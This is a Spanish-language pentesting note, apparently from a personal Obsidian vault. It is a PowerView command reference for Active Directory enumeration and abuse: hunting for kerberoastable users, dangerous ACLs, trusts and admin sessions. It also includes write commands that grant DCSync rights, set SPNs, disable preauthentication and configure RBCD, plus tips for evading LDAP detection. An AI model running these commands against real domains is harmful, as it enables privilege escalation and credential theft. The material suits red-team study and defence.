---
tags:
  - Active-Directory
  - Windows
  - Pentesting/Enumeracion
Descripción: "Funciones de PowerView por objetivo: dominio y objetos, caza de ACLs, trusts, user hunting (dónde está el DA) y las que escriben para abusar"
Fecha de actualización: 2026-11-23
Nota previa: "[[00 - PowerView - qué es y su estado hoy]]"
Nota siguiente: ""
Area: "[[PowerView.base|PowerView]]"
---
---

Referencia operativa. Cárgalo en memoria (`. .\PowerView.ps1` o `powershell-import` del C2). Casi toda función acepta `-Properties`, `-Domain` y `-Server` para apuntar a otro dominio/DC.

# Dominio y objetos

```powershell
Get-Domain; Get-DomainController; Get-DomainPolicy        # panorama y política de contraseñas
Get-DomainUser -Properties samaccountname,description,memberof
Get-DomainComputer -Properties dnshostname,operatingsystem
Get-DomainGroup '*admin*'; Get-DomainGroupMember 'Domain Admins' -Recurse
```

# Objetivos de credenciales (alto valor)

```powershell
Get-DomainUser -SPN -Properties samaccountname,serviceprincipalname    # kerberoasteables → [[26 - Kerberoasting]]
Get-DomainUser -PreauthNotRequired                                     # AS-REP roasteables → [[27 - AS-REP Roasting]]
Get-DomainUser -LDAPFilter '(userAccountControl:1.2.840.113556.1.4.803:=1048576)'   # unconstrained delegation
Get-DomainComputer -TrustedToAuth                                      # constrained delegation
```

# Caza de ACLs

```powershell
Find-InterestingDomainAcl -ResolveGUIDs | ?{ $_.IdentityReferenceName -notmatch 'Domain Admins' }
Get-DomainObjectAcl -Identity 'TARGET' -ResolveGUIDs | ?{ $_.ActiveDirectoryRights -match 'GenericAll|WriteDacl|WriteOwner' }
```

<mark style="background: #FF5582A6;">`Find-InterestingDomainAcl -ResolveGUIDs` es la función estrella</mark>: lista qué principal tiene derechos peligrosos sobre qué objeto — la materia prima de [[30 - Tácticas de abuso de ACLs]] (lo que BloodHound pinta como aristas ACL).

# Trusts

```powershell
Get-DomainTrust; Get-ForestTrust
Get-DomainTrustMapping                 # recorre recursivamente todos los trusts alcanzables
```

# User hunting: ¿dónde está logueado un admin?

```powershell
Find-DomainUserLocation -UserGroupIdentity 'Domain Admins'   # dónde tiene sesión un DA (objetivo de lateral)
Find-LocalAdminAccess                                        # en qué equipos eres admin local
Get-DomainGPOUserLocalGroupMapping -LocalGroup Administrators # quién es admin local vía GPO
Find-DomainShare -CheckShareAccess; Find-InterestingDomainShareFile
```

<mark style="background: #8000E1A6;">Esta familia es el "dónde ataco ahora"</mark>: cruza quién es privilegiado con dónde tiene sesión, que es exactamente la ruta que BloodHound automatiza con `HasSession`.

# Las que escriben (ya es abuso, no enum)

```powershell
Set-DomainObject -Identity svc -Set @{serviceprincipalname='x/y'}   # targeted kerberoasting
Set-DomainObject -Identity user -XOR @{useraccountcontrol=4194304}  # targeted AS-REP (activa DONT_REQ_PREAUTH)
Add-DomainObjectAcl -TargetIdentity 'DC=corp,DC=local' -PrincipalIdentity user -Rights DCSync   # concede DCSync
Set-DomainObject TARGET$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=...}   # RBCD
```

> [!warning]+ Huella
> Las lecturas masivas de PowerView (sobre todo `Get-DomainUser`/`Get-DomainObjectAcl` sin filtro) son el recon LDAP que MDI y el evento `1644` detectan. Filtra por lo que buscas, no barras; y las funciones de escritura dejan `5136`. Detección/evasión en [[17 - Detección y evasión de la enumeración LDAP]] y [[64 - Detección y evasión en AD]].
>
> Fuentes: [HarmJ0y — PowerView cheat sheet](https://gist.github.com/HarmJ0y/184f9822b195c52dd50c379ed3117993), [PowerSploit/Recon](https://github.com/PowerShellMafia/PowerSploit/tree/master/Recon). Estado y alternativas en [[00 - PowerView - qué es y su estado hoy]].
